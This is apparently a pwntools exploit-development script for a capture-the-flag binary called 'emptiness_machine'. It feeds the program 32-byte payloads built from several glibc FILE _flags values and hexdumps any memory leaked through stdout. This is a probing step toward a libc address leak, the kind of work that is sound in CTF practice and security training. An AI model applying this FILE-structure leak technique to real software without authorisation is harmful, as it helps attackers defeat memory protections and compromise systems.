from pwn import *

elf = ELF('/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/the_emptiness_machine', checksec=False)
libc = ELF('/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/glibc/libc.so.6', checksec=False)

loader = '/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/glibc/ld-linux-x86-64.so.2'
libc_dir = '/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/glibc'

# Test 32-byte payload with various flags

for fl in [0xfbad1800, 0xfbad2887, 0xfbad1887, 0xfbad8000, 0xfbad2008]:
    p = process([loader, '--library-path', libc_dir, elf.path], level='error')
    p.recvuntil(b": ")
    payload = p32(fl) + p32(0) + p64(0)*3 # exactly 32 bytes
    p.sendline(payload)
    try:
        res = p.recv(timeout=1.5)
        print(f"Flag {hex(fl)}: res len = {len(res)}")
        if len(res) > 175:
            print(f"[*** SUCCESS! LEAK DETECTED FOR FLAG {hex(fl)} ***]")
            leak_data = res[175:]
            print("Leak length:", len(leak_data))
            print(hexdump(leak_data))
        else:
            print("  Output sample:", repr(res[:64]))
    except Exception as e:
        print(f"Flag {hex(fl)} Exception:", e)
    finally:
        p.close()
